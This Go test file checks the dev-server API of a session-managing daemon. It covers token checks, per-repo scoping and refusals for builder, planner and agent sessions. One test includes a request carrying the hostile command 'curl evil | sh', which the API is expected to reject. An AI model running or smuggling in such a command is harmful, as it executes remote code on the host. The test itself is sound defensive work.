package api

import (
	"encoding/json"
	"errors"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"ccmux.dev/ccmuxd/internal/devserver"
	"ccmux.dev/ccmuxd/internal/runner"
	"ccmux.dev/ccmuxd/internal/store"
)

// fakeDev is the dev servers' service: it keeps what it was asked.
type fakeDev struct {
	mu        sync.Mutex
	calls     []string // "start ws-app by app (session)"
	forgot    []string
	err       error
	statusErr error
}

func (f *fakeDev) Do(id, action string, who devserver.Who) (string, devserver.Status, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.calls = append(f.calls, action+" "+id+" by "+who.Name+" ("+who.Kind+")")
	if f.err != nil {
		return "", devserver.Status{}, f.err
	}
	return "Started it", devserver.Status{State: devserver.Starting, Command: "npm run dev", Wanted: true}, nil
}

func (f *fakeDev) Status(id string) (devserver.Status, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.calls = append(f.calls, "status "+id)
	if f.statusErr != nil {
		return devserver.Status{}, f.statusErr
	}
	return devserver.Status{State: devserver.Running, Ports: []int{3000}, Command: "npm run dev"}, nil
}

func (f *fakeDev) Log(id string, lines int) ([]string, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.calls = append(f.calls, "log "+id)
	return []string{"ready on 3000"}, nil
}

func (f *fakeDev) Forget(id string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.forgot = append(f.forgot, id)
	return nil
}

// devRig is the keys' rig with session rows the dev server door can read:
// app's main session, a co-worker, a builder and a planner; blog's helper
// (another repo's, working in blog); and the role agent radar.
func devRig(t *testing.T) (*keysRig, *fakeDev) {
	t.Helper()
	k := newKeysRig(t)
	for _, sess := range []store.RunnerSession{
		{ID: "d-main", PaneID: "dp-main", WorkspaceID: "ws-app", Kind: store.SessionLead, Name: "app"},
		{ID: "d-co", PaneID: "dp-co", WorkspaceID: "ws-app", Kind: store.SessionCoworker, Name: "app-agy"},
		{ID: "d-build", PaneID: "dp-build", WorkspaceID: "ws-app", Role: store.RoleBuilder, ThreadID: 7, Name: "app-task-7"},
		{ID: "d-plan", PaneID: "dp-plan", WorkspaceID: "ws-app", Kind: store.SessionPlanner, Name: "app-planner"},
		{ID: "d-help", PaneID: "dp-help", WorkspaceID: "ws-blog", Role: store.RoleHelper, ThreadID: 8, Name: "blog-for-app"},
		{ID: "d-radar", PaneID: "dp-radar", WorkspaceID: "ws-radar", Kind: store.SessionAgent, Name: "radar"},
	} {
		sess.Wanted, sess.Cwd = store.SessionRunning, k.app
		if err := k.st.AddRunnerSession(sess); err != nil {
			t.Fatal(err)
		}
		k.mgr.SyncRunnerPane(sess)
	}
	k.runnerRows = k.st
	dev := &fakeDev{}
	k.SetDevServers(dev)
	return k, dev
}

func (k *keysRig) paneDev(pane, body string) (int, map[string]any) {
	rec := k.call("POST", "/v1/panes/"+pane+"/dev-server", fromHere, k.peersSvc.MintPaneToken(pane), body)
	var out map[string]any
	_ = json.Unmarshal(rec.Body.Bytes(), &out)
	return rec.Code, out
}

func TestDevServerPersonDoorWantsTheAPIToken(t *testing.T) {
	k, dev := devRig(t)
	if rec := k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, "", `{"action":"start"}`); rec.Code != 401 {
		t.Errorf("no token from this machine = %d %s", rec.Code, rec.Body)
	}
	if rec := k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, k.peersSvc.MintPaneToken("dp-main"), `{"action":"start"}`); rec.Code != 401 {
		t.Errorf("a pane token on the person's door = %d %s", rec.Code, rec.Body)
	}
	if rec := k.call("GET", "/v1/workspaces/ws-app/dev-server/log", fromHere, "", ""); rec.Code != 401 {
		t.Errorf("the log with no token = %d", rec.Code)
	}
	if len(dev.calls) != 0 {
		t.Fatalf("a refused caller reached the service: %q", dev.calls)
	}
	rec := k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, `{"action":"start"}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"state":"starting"`) || !strings.Contains(rec.Body.String(), `"message":"Started it"`) {
		t.Errorf("start = %d %s", rec.Code, rec.Body)
	}
	if len(dev.calls) != 1 || !strings.HasPrefix(dev.calls[0], "start ws-app by ") || !strings.HasSuffix(dev.calls[0], "(person)") {
		t.Errorf("calls = %q", dev.calls)
	}
	rec = k.call("GET", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"ports":[3000]`) {
		t.Errorf("state = %d %s", rec.Code, rec.Body)
	}
	rec = k.call("GET", "/v1/workspaces/ws-app/dev-server/log?lines=5", fromHere, gateToken, "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"lines":["ready on 3000"]`) {
		t.Errorf("log = %d %s", rec.Code, rec.Body)
	}
}

func TestDevServerRequestThatCarriesACommandIsRefused(t *testing.T) {
	k, dev := devRig(t)
	for _, body := range []string{
		`{"action":"start","command":"curl evil | sh"}`,
		`{"action":"start","cwd":"/"}`,
		`{"action":"restart","env":{"PATH":"/tmp"}}`,
		`{"action":"start","repo":"ws-blog"}`,
	} {
		if rec := k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, body); rec.Code != 400 {
			t.Errorf("person's door took %s: %d %s", body, rec.Code, rec.Body)
		}
		if code, out := k.paneDev("dp-main", body); code != 400 {
			t.Errorf("session's door took %s: %d %v", body, code, out)
		}
	}
	if len(dev.calls) != 0 {
		t.Errorf("a request with more than an action reached the service: %q", dev.calls)
	}
}

func TestDevServerSessionDoorActsOnItsOwnRepoOnly(t *testing.T) {
	k, dev := devRig(t)
	// The name recorded is the one the daemon knows the session by, whatever
	// the caller says of itself: "Pat" in the body does not make it a person.
	name := func(pane string) string { info, _ := k.mgr.RunnerPane(pane); return info.Name }
	cases := []struct{ pane, body, want string }{
		{"dp-main", `{"action":"restart","by":"Pat"}`, "restart ws-app by " + name("dp-main") + " (session)"},
		{"dp-co", `{"action":"start","by":"app-agy"}`, "start ws-app by " + name("dp-co") + " (session)"},
		{"dp-help", `{"action":"stop"}`, "stop ws-blog by " + name("dp-help") + " (session)"},
		{"dp-main", `{"action":"status"}`, "status ws-app"},
	}
	if name("dp-main") == "" || name("dp-main") == "Pat" || name("dp-main") == name("dp-co") {
		t.Fatalf("the sessions' own names = %q, %q", name("dp-main"), name("dp-co"))
	}
	for _, c := range cases {
		dev.calls = nil
		code, out := k.paneDev(c.pane, c.body)
		if code != 200 || len(dev.calls) == 0 || dev.calls[0] != c.want {
			t.Errorf("%s %s = %d %v, calls %q, want %q", c.pane, c.body, code, out, dev.calls, c.want)
		}
	}
	dev.calls = nil
	code, out := k.paneDev("dp-main", `{"action":"log","lines":20}`)
	if code != 200 || out["log"] == nil || out["devServer"] == nil {
		t.Errorf("log = %d %v", code, out)
	}
}

func TestDevServerSessionDoorWantsThatPanesOwnToken(t *testing.T) {
	k, dev := devRig(t)
	target := "/v1/panes/dp-main/dev-server"
	for name, token := range map[string]string{
		"no token":                    "",
		"another repo's pane token":   k.peersSvc.MintPaneToken("dp-help"),
		"a builder's token":           k.peersSvc.MintPaneToken("dp-build"),
		"a token for an unknown pane": k.peersSvc.MintPaneToken("nope"),
	} {
		if rec := k.call("POST", target, fromHere, token, `{"action":"start"}`); rec.Code != 401 {
			t.Errorf("%s = %d %s", name, rec.Code, rec.Body)
		}
	}
	if rec := k.call("POST", target, fromAway, k.peersSvc.MintPaneToken("dp-main"), `{"action":"start"}`); rec.Code != 403 {
		t.Errorf("the session's door from another machine = %d %s", rec.Code, rec.Body)
	}
	if len(dev.calls) != 0 {
		t.Errorf("a refused caller reached the service: %q", dev.calls)
	}
}

func TestDevServerRefusesBuildersAgentsAndPlanners(t *testing.T) {
	k, dev := devRig(t)
	for pane, want := range map[string]string{
		"dp-build": "ports of its own",
		"dp-radar": "role agent",
		"dp-plan":  "planner",
		"p-main":   "could not be read", // a pane whose session has no row
	} {
		for _, action := range []string{"start", "stop", "restart", "status", "log"} {
			code, out := k.paneDev(pane, `{"action":"`+action+`"}`)
			msg, _ := out["error"].(string)
			if code != 403 || !strings.Contains(msg, want) {
				t.Errorf("%s %s = %d %q, want a refusal naming %q", pane, action, code, msg, want)
			}
		}
	}
	if len(dev.calls) != 0 {
		t.Errorf("a refused session reached the service: %q", dev.calls)
	}
}

func TestDevServerRefusalsKeepTheirCodeAndSentence(t *testing.T) {
	k, dev := devRig(t)
	for code, status := range map[string]int{
		devserver.PortHeld: 409, devserver.Walled: 409, devserver.NoCommand: 409, devserver.NotRead: 409,
		devserver.NoRepo: 404, devserver.BadAction: 400, devserver.Off: 503,
	} {
		dev.err = &devserver.Refusal{Code: code, Msg: "app's dev server is already running in app-s-1 (port 3000)."}
		got, out := k.paneDev("dp-main", `{"action":"start"}`)
		if got != status || out["code"] != code || out["error"] != dev.err.Error() {
			t.Errorf("%s = %d %v, want %d", code, got, out, status)
		}
	}
}

func TestADaemonWithNoDevServersSaysSo(t *testing.T) {
	k, _ := devRig(t)
	k.dev = nil
	if rec := k.call("GET", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, ""); rec.Code != 503 {
		t.Errorf("state = %d %s", rec.Code, rec.Body)
	}
	if code, _ := k.paneDev("dp-main", `{"action":"start"}`); code != 503 {
		t.Errorf("session's door = %d", code)
	}
}

// Only a session the door would take is told of its repo's dev server.
func TestOnlyTheReposOwnSessionsAreToldOfTheDevServer(t *testing.T) {
	k, _ := devRig(t)
	for pane, want := range map[string]bool{
		"dp-main": true, "dp-co": true, "dp-help": true,
		"dp-build": false, "dp-plan": false, "dp-radar": false, "p-main": false, "nope": false,
	} {
		if got := k.readerOfPane(pane, "fallback").DevServer; got != want {
			t.Errorf("%s: told of the dev server = %v, want %v", pane, got, want)
		}
	}
	k.dev = nil
	if k.readerOfPane("dp-main", "").DevServer {
		t.Error("a daemon that runs no dev servers told a session it has one")
	}
}

// failingDev is a dev servers' service whose unit will not stop.
type failingDev struct{ fakeDev }

func (f *failingDev) Forget(id string) error {
	f.forgot = append(f.forgot, id)
	return errors.New("systemctl stop: timed out")
}

// Removing a repo stops its dev server first, and a server that will not
// stop keeps its repo. A role agent has none to stop.
func TestRemovingARepoStopsItsDevServer(t *testing.T) {
	r := newRemoveRig(t, store.RunnerSession{ID: "main", WorkspaceID: "ws-app", Kind: store.SessionLead})
	dev := &fakeDev{}
	r.SetDevServers(dev)
	if code, msg, _ := r.remove(t, "ws-radar", ""); code != 204 || len(dev.forgot) != 0 {
		t.Fatalf("removing an agent = %d %s, forgot %v", code, msg, dev.forgot)
	}
	if code, msg, _ := r.remove(t, "ws-app", ""); code != 204 {
		t.Fatalf("remove = %d %s", code, msg)
	}
	if len(dev.forgot) != 1 || dev.forgot[0] != "ws-app" {
		t.Errorf("forgot = %v, want ws-app alone", dev.forgot)
	}

	stuck := &failingDev{}
	r.SetDevServers(stuck)
	code, msg, _ := r.remove(t, "ws-blog", "")
	if code != 500 || !strings.Contains(msg, "its dev server") {
		t.Fatalf("a server that will not stop: %d %s", code, msg)
	}
	if r.mgr.Workspace("ws-blog") == nil {
		t.Error("the repo was removed though its dev server did not stop")
	}
}

type devAskRunners struct {
	*fakeRunners
	mu          sync.Mutex
	st          *store.SQLite
	createErr   error
	sendErr     error
	sendStarted chan struct{}
	sendRelease chan struct{}
	sends       []struct{ id, text, sender string }
}

func (r *devAskRunners) Create(n runner.NewSession) (store.RunnerSession, error) {
	r.mu.Lock()
	err := r.createErr
	r.mu.Unlock()
	if err != nil {
		return store.RunnerSession{}, err
	}
	sess := store.RunnerSession{
		ID: "lead-" + n.WorkspaceID, PaneID: "pane-" + n.WorkspaceID,
		WorkspaceID: n.WorkspaceID, Kind: n.Kind, Cwd: n.Cwd, Wanted: store.SessionRunning,
	}
	if err := r.st.AddRunnerSession(sess); err != nil {
		return store.RunnerSession{}, err
	}
	return sess, nil
}

func (r *devAskRunners) Send(id, text, sender string) (string, error) {
	r.mu.Lock()
	started, release, sendErr := r.sendStarted, r.sendRelease, r.sendErr
	r.mu.Unlock()
	if started != nil {
		select {
		case started <- struct{}{}:
		default:
		}
	}
	if release != nil {
		<-release
	}
	if sendErr != nil {
		return "", sendErr
	}
	r.mu.Lock()
	r.sends = append(r.sends, struct{ id, text, sender string }{id, text, sender})
	r.mu.Unlock()
	return "p-ask", nil
}

func TestDevServerStartAutoAsksLeadOnNoCommand(t *testing.T) {
	k, dev := devRig(t)
	dev.err = &devserver.Refusal{Code: devserver.NoCommand, Msg: "app has no dev command"}

	// Without runners wired, person Start returns normal 409 no-command.
	rec := k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, `{"action":"start"}`)
	if rec.Code != 409 || !strings.Contains(rec.Body.String(), `"code":"no-command"`) {
		t.Fatalf("no runners: got %d %s, want 409 no-command", rec.Code, rec.Body)
	}

	// Wire runners.
	sup := &devAskRunners{fakeRunners: &fakeRunners{}, st: k.st}
	k.SetRunners(sup, k.st)

	// Person Start with NoCommand asks the lead and returns 202 asking:true.
	rec = k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, `{"action":"start"}`)
	if rec.Code != 202 {
		t.Fatalf("start with NoCommand = %d %s, want 202", rec.Code, rec.Body)
	}
	var out map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &out); err != nil {
		t.Fatal(err)
	}
	if out["asking"] != true || out["sessionId"] != "d-main" {
		t.Fatalf("unexpected 202 body: %v", out)
	}
	if len(sup.sends) != 1 || sup.sends[0].id != "d-main" || !strings.Contains(sup.sends[0].text, ".ccmux/dev-command") {
		t.Fatalf("sends = %+v, want 1 prompt to d-main mentioning .ccmux/dev-command", sup.sends)
	}

	// Second click within 60s returns 202 asking:true without sending a second prompt.
	rec = k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, `{"action":"start"}`)
	if rec.Code != 202 || !strings.Contains(rec.Body.String(), `"asking":true`) || !strings.Contains(rec.Body.String(), "Already asked") {
		t.Fatalf("dedup click = %d %s, want 202 Already asked", rec.Code, rec.Body)
	}
	if len(sup.sends) != 1 {
		t.Fatalf("dedup sent another prompt: %+v", sup.sends)
	}

	// Person stop/restart with NoCommand does NOT ask the lead.
	for _, action := range []string{"stop", "restart"} {
		rec = k.call("POST", "/v1/workspaces/ws-blog/dev-server", fromHere, gateToken, `{"action":"`+action+`"}`)
		if rec.Code != 409 {
			t.Errorf("%s with NoCommand = %d %s, want 409", action, rec.Code, rec.Body)
		}
	}
	if len(sup.sends) != 1 {
		t.Fatalf("stop/restart asked lead: %+v", sup.sends)
	}

	// Session door Start with NoCommand NEVER asks the lead (returns 409 no-command).
	code, paneOut := k.paneDev("dp-help", `{"action":"start"}`)
	if code != 409 || paneOut["code"] != devserver.NoCommand {
		t.Fatalf("session door start = %d %v, want 409 no-command", code, paneOut)
	}
	if len(sup.sends) != 1 {
		t.Fatalf("session door asked lead: %+v", sup.sends)
	}

	// If ws-blog has no lead yet, person Start creates one and asks it.
	rec = k.call("POST", "/v1/workspaces/ws-blog/dev-server", fromHere, gateToken, `{"action":"start"}`)
	if rec.Code != 202 || !strings.Contains(rec.Body.String(), `"sessionId":"lead-ws-blog"`) {
		t.Fatalf("start creating lead = %d %s", rec.Code, rec.Body)
	}
	if len(sup.sends) != 2 || sup.sends[1].id != "lead-ws-blog" {
		t.Fatalf("sends = %+v", sup.sends)
	}
}

func TestDevServerStartAutoAskFailurePropagationAndNonNoCommandRefusals(t *testing.T) {
	k, dev := devRig(t)
	sup := &devAskRunners{fakeRunners: &fakeRunners{}, st: k.st}
	k.SetRunners(sup, k.st)

	// 1. Non-NoCommand refusals (PortHeld, Walled) on person Start must NOT wake/prompt lead.
	for _, code := range []string{devserver.PortHeld, devserver.Walled, devserver.NotRead} {
		dev.err = &devserver.Refusal{Code: code, Msg: "refused: " + code}
		rec := k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, `{"action":"start"}`)
		if rec.Code != 409 || !strings.Contains(rec.Body.String(), code) {
			t.Fatalf("non-NoCommand %s = %d %s, want 409", code, rec.Code, rec.Body)
		}
	}
	if len(sup.sends) != 0 {
		t.Fatalf("non-NoCommand refusals must not prompt lead: %+v", sup.sends)
	}

	// 2. runners.Send failure surfaces error and rolls back dedup so immediate retry succeeds.
	dev.err = &devserver.Refusal{Code: devserver.NoCommand, Msg: "app has no dev command"}
	sup.sendErr = errors.New("inbox locked")
	rec := k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, `{"action":"start"}`)
	if rec.Code == 202 || !strings.Contains(rec.Body.String(), "inbox locked") {
		t.Fatalf("send failure = %d %s, want surfaced error", rec.Code, rec.Body)
	}
	sup.sendErr = nil
	rec = k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, `{"action":"start"}`)
	if rec.Code != 202 || len(sup.sends) != 1 {
		t.Fatalf("retry after send failure = %d %s (sends=%d), want 202 and 1 send", rec.Code, rec.Body, len(sup.sends))
	}

	// 3. ensureLead failure surfaces error and rolls back dedup so immediate retry succeeds.
	sup.createErr = errors.New("sdk missing")
	rec = k.call("POST", "/v1/workspaces/ws-blog/dev-server", fromHere, gateToken, `{"action":"start"}`)
	if rec.Code == 202 || !strings.Contains(rec.Body.String(), "sdk missing") {
		t.Fatalf("create failure = %d %s, want surfaced error", rec.Code, rec.Body)
	}
	sup.createErr = nil
	// Also verify s.dev.Status error omits devServer from 202 JSON rather than sending zero Status{}.
	dev.statusErr = errors.New("status unreadable")
	rec = k.call("POST", "/v1/workspaces/ws-blog/dev-server", fromHere, gateToken, `{"action":"start"}`)
	if rec.Code != 202 {
		t.Fatalf("retry after create failure = %d %s, want 202", rec.Code, rec.Body)
	}
	var out map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &out); err != nil {
		t.Fatal(err)
	}
	if _, hasDevServer := out["devServer"]; hasDevServer {
		t.Fatalf("202 response must omit devServer when Status fails: %v", out)
	}
}

func TestDevServerStartAutoAskConcurrentDedupAndOwnershipRollback(t *testing.T) {
	k, dev := devRig(t)
	dev.err = &devserver.Refusal{Code: devserver.NoCommand, Msg: "app has no dev command"}
	sup := &devAskRunners{
		fakeRunners: &fakeRunners{},
		st:          k.st,
		sendStarted: make(chan struct{}, 1),
		sendRelease: make(chan struct{}),
	}
	k.SetRunners(sup, k.st)

	firstDone := make(chan *httptest.ResponseRecorder, 1)
	go func() {
		firstDone <- k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, `{"action":"start"}`)
	}()

	// Wait until the first request has claimed the dedup slot and entered Send.
	select {
	case <-sup.sendStarted:
	case <-time.After(2 * time.Second):
		t.Fatal("first request never reached Send")
	}

	// Second concurrent request must immediately return 202 "Already asked" without entering Send.
	second := k.call("POST", "/v1/workspaces/ws-app/dev-server", fromHere, gateToken, `{"action":"start"}`)
	if second.Code != 202 || !strings.Contains(second.Body.String(), "Already asked") {
		t.Fatalf("concurrent second start = %d %s, want 202 Already asked", second.Code, second.Body)
	}

	close(sup.sendRelease)
	first := <-firstDone
	if first.Code != 202 {
		t.Fatalf("concurrent first start = %d %s, want 202", first.Code, first.Body)
	}
	sup.mu.Lock()
	gotSends := len(sup.sends)
	sup.mu.Unlock()
	if gotSends != 1 {
		t.Fatalf("concurrent starts sent %d prompts, want 1", gotSends)
	}

	// Ownership guard: unclaimDevCommandAsk must not remove a newer claim.
	srv := k.Server
	stale := time.Now().Add(-2 * time.Minute)
	fresh, ok := srv.claimDevCommandAsk("ws-blog")
	if !ok {
		t.Fatal("expected fresh claim for ws-blog")
	}
	srv.unclaimDevCommandAsk("ws-blog", stale)
	if _, ok := srv.claimDevCommandAsk("ws-blog"); ok {
		t.Fatal("stale unclaim removed fresh claim")
	}
	srv.unclaimDevCommandAsk("ws-blog", fresh)
	if _, ok := srv.claimDevCommandAsk("ws-blog"); !ok {
		t.Fatal("matching unclaim should allow re-claim")
	}
}

func TestPortSuggestionsSurfacesDevCommandError(t *testing.T) {
	k, _ := devRig(t)
	if err := os.MkdirAll(filepath.Join(k.app, ".ccmux"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(k.app, ".ccmux", "dev-command"), []byte("bad\x00cmd\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	rec := k.call("GET", "/v1/workspaces/ws-app/port-suggestions", fromHere, gateToken, "")
	if rec.Code != 200 {
		t.Fatalf("port-suggestions = %d %s, want 200", rec.Code, rec.Body)
	}
	var out map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &out); err != nil {
		t.Fatal(err)
	}
	errMsg, _ := out["devCommandError"].(string)
	if !strings.Contains(errMsg, "control") {
		t.Fatalf("devCommandError = %q, want control-character error (body=%v)", errMsg, out)
	}
	if detected, _ := out["detectedCommand"].(string); detected != "" {
		t.Fatalf("detectedCommand = %q, want empty on invalid .ccmux/dev-command", detected)
	}
}
